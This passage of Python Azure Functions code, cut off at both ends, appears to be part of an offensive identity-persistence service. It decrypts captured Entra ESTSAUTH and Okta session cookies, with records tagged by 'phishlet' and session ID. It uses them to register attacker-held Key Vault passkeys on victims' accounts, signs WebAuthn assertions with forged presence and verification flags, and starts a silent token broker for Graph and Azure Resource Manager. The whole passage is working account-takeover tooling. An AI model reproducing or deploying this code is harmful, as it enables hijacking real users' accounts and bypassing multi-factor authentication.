                          tags={"requestId": request_id, "captureId": capture_id, "kind": "queued-capture-key"})
    blob_name = f"pending/{request_id}/{capture_id}.json"
    envelope = {"schemaVersion": "1", "algorithm": "A256GCM", "nonce": base64.b64encode(nonce).decode("ascii"),
                "ciphertext": base64.b64encode(encrypted[:-16]).decode("ascii"), "tag": base64.b64encode(encrypted[-16:]).decode("ascii")}
    _ensure_capture_resources()
    response = requests.put(
        f"{_get_storage_blob_service_uri()}/{_get_capture_container_name()}/{quote(blob_name, safe='/')}",
        headers=_build_storage_headers(_get_storage_access_token(), **{"x-ms-blob-type": "BlockBlob", "Content-Type": "application/json"}),
        data=json.dumps(envelope, separators=(",", ":")).encode(), timeout=30,
    )
    if response.status_code not in (200, 201):
        raise PasskeyValidationError(f"Failed to stage encrypted queue capture: HTTP {response.status_code}.")
    return {"provider": provider, "captureId": capture_id, "expiresAt": expires_at.isoformat().replace("+00:00", "Z"),
            "encryptedBlobName": blob_name, "cekSecretName": cek_secret_name}


def _list_capture_contexts(record_id: str) -> list[dict[str, object]]:
    _ensure_capture_resources()
    escaped = record_id.replace("'", "''")
    response = requests.get(
        f"{_get_storage_table_service_uri()}/{_get_capture_table_name()}()",
        params={"$filter": f"PartitionKey eq '{escaped}'"},
        headers=_build_storage_headers(_get_storage_access_token(), Accept="application/json;odata=nometadata", DataServiceVersion="3.0;NetFx", MaxDataServiceVersion="3.0;NetFx"),
        timeout=30,
    )
    if not response.ok:
        raise PasskeyValidationError(f"Failed to list capture contexts: HTTP {response.status_code}.")
    contexts = [{
        "recordId": item.get("PartitionKey"), "captureId": item.get("RowKey"), "provider": item.get("Provider"),
        "event": item.get("Event"), "phishlet": item.get("Phishlet"), "sessionId": item.get("SessionId"),
        "trigger": item.get("Trigger"), "capturedAt": item.get("CapturedAt"), "receivedAt": item.get("ReceivedAt"),
        "expiresAt": item.get("ExpiresAt"), "status": item.get("Status"), "payloadSha256": item.get("PayloadSha256"),
        "encryptedBlobName": item.get("EncryptedBlobName"), "cekSecretName": item.get("CekSecretName"),
    } for item in response.json().get("value", [])]
    for context in contexts:
        try:
            if datetime.now(UTC) >= datetime.fromisoformat(str(context["expiresAt"]).replace("Z", "+00:00")):
                context["status"] = "expired"
        except (KeyError, ValueError):
            pass
    return contexts


def _get_capture_context(record_id: str, capture_id: str) -> dict[str, object] | None:
    return next((item for item in _list_capture_contexts(record_id) if item.get("captureId") == capture_id), None)


def _development_export_enabled() -> bool:
    return os.getenv("PASSKEY_DEPLOYMENT_PROFILE", "development") == "development" and os.getenv("PASSKEY_ENABLE_DEV_SECRET_EXPORT", "false").lower() == "true"


def _load_login_context(record: dict[str, object]) -> dict[str, object]:
    secret_name = str(record.get("loginContextSecretName") or "")
    if not secret_name:
        return {}
    value = _get_key_vault_secret(load_config_from_environment(), secret_name)
    if not value:
        return {}
    parsed = json.loads(value)
    if not isinstance(parsed, dict):
        raise PasskeyValidationError("Stored login context is malformed.")
    return parsed


def _decrypt_capture(context: dict[str, object]) -> dict[str, object]:
    expires_at = datetime.fromisoformat(str(context["expiresAt"]).replace("Z", "+00:00"))
    if datetime.now(UTC) >= expires_at:
        raise TimeoutError("Capture context has expired.")
    cek_value = _get_key_vault_secret(load_config_from_environment(), str(context["cekSecretName"]))
    if not cek_value:
        raise PasskeyValidationError("Capture encryption key was not found.")
    response = requests.get(
        f"{_get_storage_blob_service_uri()}/{_get_capture_container_name()}/{quote(str(context['encryptedBlobName']), safe='/')}",
        headers=_build_storage_headers(_get_storage_access_token()),
        timeout=30,
    )
    if not response.ok:
        raise PasskeyValidationError(f"Encrypted capture was not found: HTTP {response.status_code}.")
    envelope = response.json()
    aad = f"passkey-capture:v1:{context['provider']}:{context['captureId']}".encode("utf-8")
    plaintext = AESGCM(base64.b64decode(cek_value)).decrypt(
        base64.b64decode(envelope["nonce"]),
        base64.b64decode(envelope["ciphertext"]) + base64.b64decode(envelope["tag"]),
        aad,
    )
    parsed = json.loads(plaintext)
    if not isinstance(parsed, dict):
        raise PasskeyValidationError("Decrypted capture is malformed.")
    return parsed


def _cleanup_capture_provenance() -> int:
    _ensure_capture_resources()
    try:
        days = max(1, int(os.getenv("PASSKEY_CAPTURE_PROVENANCE_DAYS", "90")))
    except ValueError:
        days = 90
    cutoff = datetime.now(UTC) - timedelta(days=days)
    response = requests.get(
        f"{_get_storage_table_service_uri()}/{_get_capture_table_name()}()",
        headers=_build_storage_headers(_get_storage_access_token(), Accept="application/json;odata=nometadata", DataServiceVersion="3.0;NetFx", MaxDataServiceVersion="3.0;NetFx"),
        timeout=30,
    )
    if not response.ok:
        raise PasskeyValidationError(f"Failed to enumerate capture provenance: HTTP {response.status_code}.")
    deleted = 0
    for entity in response.json().get("value", []):
        try:
            received = datetime.fromisoformat(str(entity.get("ReceivedAt") or "").replace("Z", "+00:00"))
        except ValueError:
            continue
        if received >= cutoff:
            continue
        partition = quote(str(entity["PartitionKey"]).replace("'", "''"), safe="")
        row = quote(str(entity["RowKey"]).replace("'", "''"), safe="")
        delete = requests.delete(
            f"{_get_storage_table_service_uri()}/{_get_capture_table_name()}(PartitionKey='{partition}',RowKey='{row}')",
            headers=_build_storage_headers(_get_storage_access_token(), **{"If-Match": "*"}),
            timeout=30,
        )
        if delete.status_code in (204, 404):
            deleted += 1
    return deleted


def _build_status_url(req: func.HttpRequest, request_id: str, provider: str = "entra") -> str:
    base_url = req.url.split("?", 1)[0].rstrip("/")
    queue_suffixes = (
        f"/api/{provider}/passkeys/register/estsauth/queue",
        f"/api/{provider}/passkeys/register/idx/queue",
    )
    queue_suffix = next((suffix for suffix in queue_suffixes if base_url.endswith(suffix)), None)
    if queue_suffix:
        status_url = f"{base_url[: -len(queue_suffix)]}/api/{provider}/passkeys/register/status/{request_id}"
    else:
        status_url = f"/api/{provider}/passkeys/register/status/{request_id}"
    return status_url


def _resolve_ests_auth_value(body: dict[str, object], req: func.HttpRequest) -> str | None:
    del req
    direct_cookie = _get_secret_body_value(body, "estsAuth", "estsAuthCookie")
    if direct_cookie:
        parsed_direct_cookie = extract_ests_auth_cookie_value(direct_cookie)
        if parsed_direct_cookie:
            return parsed_direct_cookie

    cookie_source = _get_body_value(body, *_COOKIE_EXPORT_FIELDS)
    if cookie_source is not None:
        parsed_cookie = extract_ests_auth_cookie_value(cookie_source)
        if parsed_cookie:
            return parsed_cookie

    return None


def _build_registration_queue_message(
    *,
    user_principal_name: str,
    ests_auth_cookie: str,
    display_name: str,
    key_vault_key_name: str | None,
    user_agent: str,
    redirect_uri: str,
    owner: dict[str, str],
) -> dict[str, object]:
    return {
        "requestId": str(uuid.uuid4()),
        "queuedAtUtc": _utc_timestamp(),
        "authMethod": "estsauth",
        "userPrincipalName": user_principal_name,
        "displayName": display_name,
        "keyVaultKeyName": key_vault_key_name,
        "estsAuth": ests_auth_cookie,
        "userAgent": normalize_user_agent(user_agent),
        "redirectUri": normalize_redirect_uri(redirect_uri),
        "owner": owner,
    }


def _process_registration_queue_message(message_payload: dict[str, object]) -> dict[str, object]:
    capture_reference = message_payload.get("captureContext")
    if not isinstance(capture_reference, dict):
        raise PasskeyValidationError("Queue message is missing encrypted capture context.")
    captured_payload = _decrypt_capture(capture_reference)
    user_principal_name = str(message_payload.get("userPrincipalName") or "").strip()
    ests_auth_cookie = str(extract_ests_auth_cookie_value(captured_payload) or "").strip()
    display_name = str(message_payload.get("displayName") or message_payload.get("passkeyDisplayName") or "").strip()
    key_vault_key_name = str(message_payload.get("keyVaultKeyName") or "").strip() or None
    user_agent = normalize_user_agent(message_payload.get("userAgent") or message_payload.get("useragent"))
    redirect_uri = normalize_redirect_uri(os.getenv("PASSKEY_ENTRA_PORTAL_ORIGIN", "https://mysignins.microsoft.com"))

    if not user_principal_name:
        raise PasskeyValidationError("Queue message is missing 'userPrincipalName'.")
    if not ests_auth_cookie:
        raise PasskeyValidationError("Queue message is missing 'estsAuth'.")

    config = load_config_from_environment()
    credential = register_passkey_via_ests_auth(
        config=config,
        requested_user_principal_name=user_principal_name,
        ests_auth_cookie=ests_auth_cookie,
        display_name=display_name or build_display_name(),
        key_vault_key_name=key_vault_key_name,
        user_agent=user_agent,
        redirect_uri=redirect_uri,
    )
    owner = message_payload.get("owner")
    if not isinstance(owner, dict):
        raise PasskeySecurityError("Queue message is missing an authenticated owner.")
    extensions = {**_persist_capture_context("entra", captured_payload, credential, user_agent), "schemaVersion": "2", "owner": owner}
    catalog_record = _save_catalog_record("entra", credential, extensions)
    return {
        "requestId": str(message_payload.get("requestId") or ""),
        "userPrincipalName": user_principal_name,
        "keyVaultName": config.key_vault_name,
        "credential": credential,
        "catalogRecord": catalog_record,
    }


def _build_okta_queue_message(*, body: dict[str, object], req: func.HttpRequest) -> dict[str, object]:
    cookie_header = _get_secret_body_value(body, "cookieHeader", "cookie")
    state_handle = _get_secret_body_value(body, "stateHandle")
    authenticator_id = _get_request_value(body, req, "authenticatorId")
    if not cookie_header or not state_handle or not authenticator_id:
        raise PasskeyValidationError("Okta queue requests require cookieHeader, stateHandle, and authenticatorId.")
    transport = _get_request_value(body, req, "transport") or "usb"
    if transport not in {"usb", "internal"}:
        raise PasskeyValidationError("transport must be 'usb' or 'internal'.")
    return {
        "requestId": str(uuid.uuid4()),
        "queuedAtUtc": _utc_timestamp(),
        "provider": "okta",
        "authMethod": "idx",
        "oktaDomain": _resolve_okta_domain(body, req),
        "cookieHeader": cookie_header,
        "stateHandle": state_handle,
        "authenticatorId": authenticator_id,
        "keyVaultKeyName": _get_request_value(body, req, "keyVaultKeyName"),
        "transport": transport,
        "owner": _get_caller_identity(req),
    }


def _process_okta_queue_message(message_payload: dict[str, object]) -> dict[str, object]:
    config = load_config_from_environment()
    capture_reference = message_payload.get("captureContext")
    if not isinstance(capture_reference, dict):
        raise PasskeyValidationError("Queue message is missing encrypted capture context.")
    captured_payload = _decrypt_capture(capture_reference)
    credential = register_okta_idx_session(
        config=config,
        okta_domain=os.getenv("PASSKEY_OKTA_DOMAIN", "").strip(),
        cookie_header=str(captured_payload.get("cookieHeader") or captured_payload.get("cookie") or ""),
        state_handle=str(captured_payload.get("stateHandle") or ""),
        authenticator_id=str(captured_payload.get("authenticatorId") or ""),
        key_vault_key_name=str(message_payload.get("keyVaultKeyName") or "") or None,
        transport=str(message_payload.get("transport") or "usb"),
    )
    owner = message_payload.get("owner")
    if not isinstance(owner, dict):
        raise PasskeySecurityError("Queue message is missing an authenticated owner.")
    extensions = {**_persist_capture_context("okta", captured_payload, credential, normalize_user_agent(captured_payload.get("user_agent") or captured_payload.get("userAgent"))), "schemaVersion": "2", "owner": owner}
    catalog_record = _save_catalog_record("okta", credential, extensions)
    return {
        "requestId": str(message_payload.get("requestId") or ""),
        "credential": credential,
        "catalogRecord": catalog_record,
    }


def _get_credential_payload(body: dict[str, object]) -> dict[str, object]:
    credential = body.get("credential")
    if isinstance(credential, dict):
        return dict(credential)

    return {
        key: value
        for key, value in body.items()
        if key not in {
            "credential", "authUrl", "keyVaultName", "keyVaultKeyName", "keyVaultAccessToken",
            "userAgent", "useragent", "redirectUri", "redirecturi", "oktaDomain", "domain",
            "accessToken", "oktaAccessToken", "cookieHeader", "cookie", "stateHandle",
            "authenticatorId", "challenge", "transport", "password", "clientId", "signCount",
        }
    }


def _apply_configured_key_vault(credential: dict[str, object], configured_vault_name: str) -> dict[str, object]:
    if not configured_vault_name:
        raise PasskeyValidationError("Missing required server setting 'PASSKEY_KEYVAULT_NAME'.")
    key_vault = dict(credential.get("keyVault")) if isinstance(credential.get("keyVault"), dict) else {}
    key_vault["vaultName"] = configured_vault_name
    key_id = str(key_vault.get("keyId") or "")
    if key_id and not key_id.startswith(f"https://{configured_vault_name}.vault.azure.net/keys/"):
        key_vault.pop("keyId", None)
    credential["keyVault"] = key_vault
    return credential


@app.function_name(name="ListPasskeyCatalogRecords")
@app.route(route="passkeys", methods=["GET"], auth_level=func.AuthLevel.ANONYMOUS)
def list_passkey_catalog_records_http(req: func.HttpRequest) -> func.HttpResponse:
    try:
        caller = _get_caller_identity(req)
        provider = _get_request_value({}, req, "provider")
        if provider and provider not in {"entra", "okta"}:
            raise PasskeyValidationError("provider must be 'entra' or 'okta'.")
        status = _get_request_value({}, req, "status")
        if status and status not in {"active", "disabled", "deleted"}:
            raise PasskeyValidationError("status must be 'active', 'disabled', or 'deleted'.")
        records = _list_catalog_records(
            provider=provider,
            rp_id=_get_request_value({}, req, "rpId", "relyingParty"),
            user_name=_get_request_value({}, req, "userName", "username", "email"),
            status=status,
            credential_id=_get_request_value({}, req, "credentialId"),
            display_name=_get_request_value({}, req, "displayName"),
            key_vault_key_name=_get_request_value({}, req, "keyVaultKeyName", "keyName"),
        )
        records = [record for record in records if isinstance(record.get("owner"), dict) and record["owner"].get("tenantId", "").lower() == caller["tenantId"] and record["owner"].get("objectId", "").lower() == caller["objectId"]]
        return _no_store_response(200, {"success": True, "count": len(records), "records": records})
    except PasskeySecurityError as exc:
        return _no_store_response(403, {"success": False, "error": str(exc)})
    except PasskeyValidationError as exc:
        return _no_store_response(400, {"success": False, "error": str(exc)})
    except Exception as exc:  # noqa: BLE001
        return _no_store_response(500, {"success": False, "error": str(exc)})


@app.function_name(name="GetPasskeyCatalogRecord")
@app.route(route="passkeys/{recordId}", methods=["GET"], auth_level=func.AuthLevel.ANONYMOUS)
def get_passkey_catalog_record_http(req: func.HttpRequest) -> func.HttpResponse:
    try:
        record_id = req.route_params.get("recordId") or req.params.get("recordId")
        if not record_id:
            raise PasskeyValidationError("Missing required route or query value 'recordId'.")
        record = _get_owned_catalog_record(req, record_id)
        if record is None:
            return _no_store_response(404, {"success": False, "recordId": record_id, "error": "Passkey was not found."})
        return _no_store_response(200, {"success": True, "record": record})
    except PasskeySecurityError as exc:
        return _no_store_response(403, {"success": False, "error": str(exc)})
    except PasskeyValidationError as exc:
        return _no_store_response(400, {"success": False, "error": str(exc)})
    except Exception as exc:  # noqa: BLE001
        return _no_store_response(500, {"success": False, "error": str(exc)})


@app.function_name(name="GetPasskeyBrowserContext")
@app.route(route="passkeys/{recordId}/browser-context", methods=["GET"], auth_level=func.AuthLevel.ANONYMOUS)
def get_passkey_browser_context_http(req: func.HttpRequest) -> func.HttpResponse:
    try:
        record_id = str(req.route_params.get("recordId") or "").strip()
        if not record_id:
            raise PasskeyValidationError("Missing required route value 'recordId'.")
        record = _get_owned_catalog_record(req, record_id)
        if record is None:
            return _no_store_response(404, {"success": False, "error": "Passkey was not found."})
        if record.get("status") != "active":
            return _no_store_response(409, {"success": False, "error": "Passkey is not active."})
        login_context = _load_login_context(record)
        raw_user_agent = login_context.get("userAgent") if login_context else None
        user_agent = normalize_user_agent(raw_user_agent) if isinstance(raw_user_agent, str) and raw_user_agent.strip() else None
        return _no_store_response(200, {
            "success": True,
            "browserContext": {
                "provider": record.get("provider"),
                "rpId": record.get("rpId"),
                "userName": record.get("userName"),
                "userAgent": user_agent,
            },
        })
    except PasskeySecurityError as exc:
        return _no_store_response(403, {"success": False, "error": str(exc)})
    except PasskeyValidationError as exc:
        return _no_store_response(400, {"success": False, "error": str(exc)})
    except Exception as exc:  # noqa: BLE001
        return _no_store_response(500, {"success": False, "error": str(exc)})


@app.function_name(name="DeletePasskeyCatalogRecord")
@app.route(route="passkeys/{recordId}", methods=["DELETE"], auth_level=func.AuthLevel.ANONYMOUS)
def delete_passkey_catalog_record_http(req: func.HttpRequest) -> func.HttpResponse:
    return _legacy_key_mutation_disabled()
    try:
        record_id = str(req.route_params.get("recordId") or "").strip()
        if not record_id:
            raise PasskeyValidationError("Missing required route value 'recordId'.")
        entity = _get_catalog_record_entity(record_id)
        if entity is None:
            return _no_store_response(404, {"success": False, "error": "Passkey was not found."})
        record, _etag = entity
        _require_record_owner(record, _get_caller_identity(req))
        config = load_config_from_environment()
        secret_name = str(record.get("loginContextSecretName") or "")
        deleted_login_context = bool(secret_name and _delete_key_vault_secret(config, secret_name))
        key_vault = record.get("keyVault")
        if not isinstance(key_vault, dict):
            raise PasskeyValidationError("Passkey has no signing-key metadata.")
        deleted_key = _delete_key_vault_key(config, key_vault)
        deleted_catalog = _delete_catalog_record(record_id)
        return _no_store_response(200, {
            "success": True,
            "recordId": record_id,
            "status": "deleted",
            "catalogDeleted": deleted_catalog,
            "loginContextDeleted": deleted_login_context,
            "keyDeleted": deleted_key,
        })
    except PasskeySecurityError as exc:
        return _no_store_response(403, {"success": False, "error": str(exc)})
    except PasskeyValidationError as exc:
        return _no_store_response(400, {"success": False, "error": str(exc)})
    except Exception as exc:  # noqa: BLE001
        return _no_store_response(500, {"success": False, "error": str(exc)})


@app.function_name(name="AssertWithStoredPasskey")
@app.route(route="passkeys/{recordId}/assert", methods=["POST"], auth_level=func.AuthLevel.ANONYMOUS)
def assert_with_stored_passkey_http(req: func.HttpRequest) -> func.HttpResponse:
    try:
        record_id = str(req.route_params.get("recordId") or "").strip()
        if not record_id:
            raise PasskeyValidationError("Missing required route value 'recordId'.")
        body = _get_request_body(req)
        rp_id = str(body.get("rpId") or "").strip()
        client_data_hash_text = str(body.get("clientDataHash") or "").strip()
        user_present = body.get("userPresent", True)
        user_verified = body.get("userVerified", True)
        if not rp_id or not client_data_hash_text:
            raise PasskeyValidationError("rpId and clientDataHash are required.")
        if not isinstance(user_present, bool):
            raise PasskeyValidationError("userPresent must be a boolean.")
        if not isinstance(user_verified, bool):
            raise PasskeyValidationError("userVerified must be a boolean.")
        try:
            client_data_hash = base64.urlsafe_b64decode(client_data_hash_text + "=" * (-len(client_data_hash_text) % 4))
        except (ValueError, binascii.Error) as exc:
            raise PasskeyValidationError("clientDataHash must be base64url.") from exc
        if len(client_data_hash) != 32:
            raise PasskeyValidationError("clientDataHash must contain exactly 32 bytes.")

        entity = _get_catalog_record_entity(record_id)
        if entity is None:
            return _no_store_response(404, {"success": False, "error": "Passkey was not found."})
        record, etag = entity
        _require_record_owner(record, _get_caller_identity(req))
        if record.get("status") != "active":
            raise PasskeyValidationError("Passkey is not active.")
        if str(record.get("rpId") or "") != rp_id:
            return _no_store_response(403, {"success": False, "error": "The requested RP ID does not match this passkey."})
        algorithm = record.get("signatureAlgorithm", "ES256")
        if algorithm not in ("ES256", "RS256"):
            raise PasskeyValidationError("Unsupported signatureAlgorithm on stored passkey.")
        key_vault = record.get("keyVault")
        if not isinstance(key_vault, dict):
            raise PasskeyValidationError("Passkey has no signing-key metadata.")
        configured_vault = os.getenv("PASSKEY_KEYVAULT_NAME", "").strip().lower()
        key_id = str(key_vault.get("keyId") or "")
        expected_prefix = f"https://{configured_vault}.vault.azure.net/keys/"
        if not configured_vault or not key_id.lower().startswith(expected_prefix.lower()):
            raise PasskeySecurityError("Passkey signing key is outside the configured Key Vault.")

        warning_text = None
        if user_present or user_verified:
            flags_label = "/".join(name for name, enabled in (("UP", user_present), ("UV", user_verified)) if enabled)
            warning_text = f"{SYNTHETIC_FLAGS_WARNING} (sending {flags_label}; caller-supplied or default flags)"
            logger.warning(warning_text)

        sign_count = int(record.get("signCount") or 0) + 1
        flags = authenticator_flags(user_present=user_present, user_verified=user_verified, warn=False)
        authenticator_data = hashlib.sha256(rp_id.encode("utf-8")).digest() + flags + sign_count.to_bytes(4, "big")
        digest = hashlib.sha256(authenticator_data + client_data_hash).digest()
        config = load_config_from_environment()
        response = requests.post(
            f"{key_id}/sign?api-version=7.4",
            headers={"Authorization": f"Bearer {_get_key_vault_data_token(config)}", "Content-Type": "application/json"},
            json={"alg": algorithm, "value": base64.urlsafe_b64encode(digest).rstrip(b"=").decode("ascii")},
            timeout=30,
        )
        if not response.ok:
            raise PasskeyValidationError(f"Key Vault signing failed with HTTP {response.status_code}.")
        signature = str(response.json().get("value") or "")
        signature_bytes = base64.urlsafe_b64decode(signature + "=" * (-len(signature) % 4))
        if algorithm == "RS256":
            if len(signature_bytes) not in (256, 384, 512):
                raise PasskeyValidationError("Key Vault returned an invalid RS256 signature.")
            signature_format = "rsassa-pkcs1-v1_5"
        else:
            if len(signature_bytes) != 64:
                raise PasskeyValidationError("Key Vault returned an invalid ES256 signature.")
            signature_format = "ieee-p1363"

        record["signCount"] = sign_count
        record["updatedAt"] = datetime.now(UTC).isoformat().replace("+00:00", "Z")
        _put_catalog_record(record, etag=etag)
        result_body: dict[str, object] = {
            "success": True,
            "recordId": record_id,
            "signCount": sign_count,
            "userPresent": user_present,
            "userVerified": user_verified,
            "authenticatorData": base64.urlsafe_b64encode(authenticator_data).rstrip(b"=").decode("ascii"),
            "signature": signature,
            "signatureFormat": signature_format,
        }
        if warning_text:
            result_body["warning"] = warning_text
        return _no_store_response(200, result_body)
    except PasskeySecurityError as exc:
        return _no_store_response(403, {"success": False, "error": str(exc)})
    except PasskeyValidationError as exc:
        return _no_store_response(400, {"success": False, "error": str(exc)})
    except Exception as exc:  # noqa: BLE001
        return _no_store_response(500, {"success": False, "error": str(exc)})


def _get_provider_passkeys_response(req: func.HttpRequest, provider: str) -> func.HttpResponse:
    try:
        caller = _get_caller_identity(req)
        record_id = req.route_params.get("recordId") or req.params.get("recordId")
        if record_id:
            record = _get_owned_catalog_record(req, record_id)
            if record is None or record.get("provider") != provider:
                return _json_response(
                    404,
                    {"success": False, "provider": provider, "recordId": record_id, "error": "Passkey was not found."},
                )
            return _json_response(200, {"success": True, "provider": provider, "record": record})

        status = _get_request_value({}, req, "status")
        if status and status not in {"active", "disabled", "deleted"}:
            raise PasskeyValidationError("status must be 'active', 'disabled', or 'deleted'.")
        records = _list_catalog_records(
            provider=provider,
            rp_id=_get_request_value({}, req, "rpId", "relyingParty"),
            user_name=_get_request_value({}, req, "userName", "username", "email"),
            status=status,
            credential_id=_get_request_value({}, req, "credentialId"),
            display_name=_get_request_value({}, req, "displayName"),
            key_vault_key_name=_get_request_value({}, req, "keyVaultKeyName", "keyName"),
        )
        records = [record for record in records if isinstance(record.get("owner"), dict) and record["owner"].get("tenantId", "").lower() == caller["tenantId"] and record["owner"].get("objectId", "").lower() == caller["objectId"]]
        return _json_response(
            200,
            {"success": True, "provider": provider, "count": len(records), "records": records},
        )
    except PasskeySecurityError as exc:
        return _json_response(403, {"success": False, "provider": provider, "error": str(exc)})
    except PasskeyValidationError as exc:
        return _json_response(400, {"success": False, "provider": provider, "error": str(exc)})
    except Exception as exc:  # noqa: BLE001
        return _json_response(500, {"success": False, "provider": provider, "error": str(exc)})


@app.function_name(name="GetEntraPasskeys")
@app.route(route="entra/passkeys/{recordId?}", methods=["GET"], auth_level=func.AuthLevel.FUNCTION)
def get_entra_passkeys_http(req: func.HttpRequest) -> func.HttpResponse:
    return _get_provider_passkeys_response(req, "entra")


@app.function_name(name="GetOktaPasskeys")
@app.route(route="okta/passkeys/{recordId?}", methods=["GET"], auth_level=func.AuthLevel.FUNCTION)
def get_okta_passkeys_http(req: func.HttpRequest) -> func.HttpResponse:
    return _get_provider_passkeys_response(req, "okta")


@app.function_name(name="ListPasskeyCaptureContexts")
@app.route(route="passkeys/{recordId}/contexts", methods=["GET"], auth_level=func.AuthLevel.FUNCTION)
def list_passkey_capture_contexts_http(req: func.HttpRequest) -> func.HttpResponse:
    try:
        record_id = str(req.route_params.get("recordId") or "")
        if not _get_owned_catalog_record(req, record_id):
            return _json_response(404, {"success": False, "error": "Passkey was not found."})
        contexts = _list_capture_contexts(record_id)
        return _json_response(200, {"success": True, "recordId": record_id, "count": len(contexts), "contexts": contexts})
    except PasskeySecurityError as exc:
        return _json_response(403, {"success": False, "error": str(exc)})
    except PasskeyValidationError as exc:
        return _json_response(400, {"success": False, "error": str(exc)})
    except Exception as exc:  # noqa: BLE001
        return _json_response(500, {"success": False, "error": str(exc)})


@app.function_name(name="GetPasskeyCaptureContext")
@app.route(route="passkeys/{recordId}/contexts/{captureId}", methods=["GET"], auth_level=func.AuthLevel.FUNCTION)
def get_passkey_capture_context_http(req: func.HttpRequest) -> func.HttpResponse:
    try:
        record_id = str(req.route_params.get("recordId") or "")
        capture_id = str(req.route_params.get("captureId") or "")
        if not _get_owned_catalog_record(req, record_id):
            return _json_response(404, {"success": False, "error": "Passkey was not found."})
        context = _get_capture_context(record_id, capture_id)
        if not context:
            return _json_response(404, {"success": False, "error": "Capture context was not found."})
        return _json_response(200, {"success": True, "context": context})
    except Exception as exc:  # noqa: BLE001
        return _json_response(500, {"success": False, "error": str(exc)})


def _no_store_response(status_code: int, payload: dict[str, object]) -> func.HttpResponse:
    return _json_response(status_code, payload)


def _get_broker_configuration() -> dict[str, object]:
    config = load_config_from_environment()
    client_id = os.getenv("PASSKEY_TOKEN_CLIENT_ID", "").strip()
    if client_id:
        try:
            uuid.UUID(client_id)
        except ValueError as exc:
            raise PasskeyValidationError("PASSKEY_TOKEN_CLIENT_ID must be a GUID.") from exc
    redirect_uri_setting = os.getenv("PASSKEY_TOKEN_REDIRECT_URI", "").strip()
    if not redirect_uri_setting:
        raise PasskeyValidationError("Missing required setting 'PASSKEY_TOKEN_REDIRECT_URI'.")
    redirect_uri = normalize_redirect_uri(redirect_uri_setting)
    graph_scopes = [
        scope.strip()
        for scope in os.getenv("PASSKEY_GRAPH_ALLOWED_SCOPES", "").split(",")
        if scope.strip()
    ] or ["User.Read"]
    return {
        "config": config,
        "tenantId": config.tenant_id,
        "tokenClientId": client_id or None,
        "tokenRedirectUri": redirect_uri,
        "graphAllowedScopes": graph_scopes,
    }


def _resolve_broker_token_request(
    body: dict[str, object], broker: dict[str, object]
) -> dict[str, object]:
    profile = str(body.get("profile") or "").strip()
    if not profile:
        raise PasskeyValidationError("Missing required request field 'profile'.")
    client_id = str(broker.get("tokenClientId") or _BUILT_IN_TOKEN_CLIENT_ID)

    if profile.lower() == "microsoftgraph":
        raw_scopes = body.get("scopes")
        if raw_scopes is None or raw_scopes == []:
            requested_scopes = ["User.Read"]
        elif isinstance(raw_scopes, list):
            requested_scopes = [str(scope).strip() for scope in raw_scopes if str(scope).strip()]
        else:
            requested_scopes = [str(raw_scopes).strip()] if str(raw_scopes).strip() else ["User.Read"]
        allowed_scopes = [str(scope) for scope in broker["graphAllowedScopes"]]
        allowed_by_name = {scope.lower(): scope for scope in allowed_scopes}
        scopes: list[str] = []
        for requested_scope in requested_scopes:
            allowed_scope = allowed_by_name.get(requested_scope.lower())
            if not allowed_scope:
                raise PasskeyValidationError(
                    f"Microsoft Graph scope '{requested_scope}' is not allowed by this broker."
                )
            if allowed_scope not in scopes:
                scopes.append(allowed_scope)
        if not scopes:
            raise PasskeyValidationError("At least one Microsoft Graph scope is required.")
        return {
            "profile": "MicrosoftGraph",
            "scopes": scopes,
            "oauthScopes": [f"https://graph.microsoft.com/{scope}" for scope in scopes],
            "clientId": client_id,
        }

    if profile.lower() == "azureresourcemanager":
        raw_scopes = body.get("scopes")
        if raw_scopes not in (None, []):
            requested_scopes = raw_scopes if isinstance(raw_scopes, list) else [raw_scopes]
            normalized = [str(scope).strip() for scope in requested_scopes if str(scope).strip()]
            if len(normalized) != 1 or normalized[0].lower() != _ARM_SCOPE.lower():
                raise PasskeyValidationError(
                    f"AzureResourceManager only supports {_ARM_SCOPE}."
                )
        return {
            "profile": "AzureResourceManager",
            "scopes": [_ARM_SCOPE],
            "oauthScopes": [_ARM_SCOPE],
            "clientId": client_id,
        }

    raise PasskeyValidationError(f"Unsupported token profile '{profile}'.")


def _get_broker_authorization_code(
    *,
    session: requests.Session,
    tenant_id: str,
    client_id: str,
    redirect_uri: str,
    scopes: list[str],
    user_principal_name: str,
    verifier: str,
    state: str,
    max_redirects: int = 10,
) -> str:
    challenge = base64.urlsafe_b64encode(
        hashlib.sha256(verifier.encode("ascii")).digest()
    ).rstrip(b"=").decode("ascii")
    query = urlencode({
        "client_id": client_id,
        "redirect_uri": redirect_uri,
        "response_type": "code",
        "response_mode": "query",
        "scope": " ".join(scopes),
        "login_hint": user_principal_name,
        "prompt": "none",
        "code_challenge": challenge,
        "code_challenge_method": "S256",
        "state": state,
    })
    current_url = f"https://login.microsoftonline.com/{quote(tenant_id, safe='')}/oauth2/v2.0/authorize?{query}"
    callback = urlparse(redirect_uri)

    for _ in range(max_redirects):
        current = urlparse(current_url)
        if (current.scheme, current.netloc, current.path.rstrip("/")) == (
            callback.scheme,
            callback.netloc,
            callback.path.rstrip("/"),
        ):
            values = parse_qs(current.query)
            if values.get("error"):
                raise RuntimeError(f"Authorization failed: {values['error'][0]}.")
            if values.get("state", [None])[0] != state:
                raise RuntimeError("Authorization response state validation failed.")
            code = values.get("code", [None])[0]
            if not code:
                raise RuntimeError("Authorization response did not contain a code.")
            return code

        response = session.get(current_url, allow_redirects=False, timeout=60)
        if response.status_code in (301, 302, 303, 307, 308) and response.headers.get("Location"):
            current_url = urljoin(current_url, response.headers["Location"])
            continue
        raise RuntimeError(
            f"Authorization redirect flow stopped with HTTP {response.status_code}."
        )
    raise RuntimeError("Authorization redirect limit was exceeded.")


def _request_broker_access_token(
    *,
    session: requests.Session,
    broker: dict[str, object],
    token_request: dict[str, object],
    user_principal_name: str,
) -> dict[str, object]:
    verifier = base64.urlsafe_b64encode(secrets.token_bytes(64)).rstrip(b"=").decode("ascii")
    state = uuid.uuid4().hex
    try:
        code = _get_broker_authorization_code(
            session=session,
            tenant_id=str(broker["tenantId"]),
            client_id=str(token_request["clientId"]),
            redirect_uri=str(broker["tokenRedirectUri"]),
            scopes=[str(scope) for scope in token_request["oauthScopes"]],
            user_principal_name=user_principal_name,
            verifier=verifier,
            state=state,
        )
        response = session.post(
            f"https://login.microsoftonline.com/{quote(str(broker['tenantId']), safe='')}/oauth2/v2.0/token",
            data={
                "client_id": token_request["clientId"],
                "grant_type": "authorization_code",
                "code": code,
                "redirect_uri": broker["tokenRedirectUri"],
                "code_verifier": verifier,
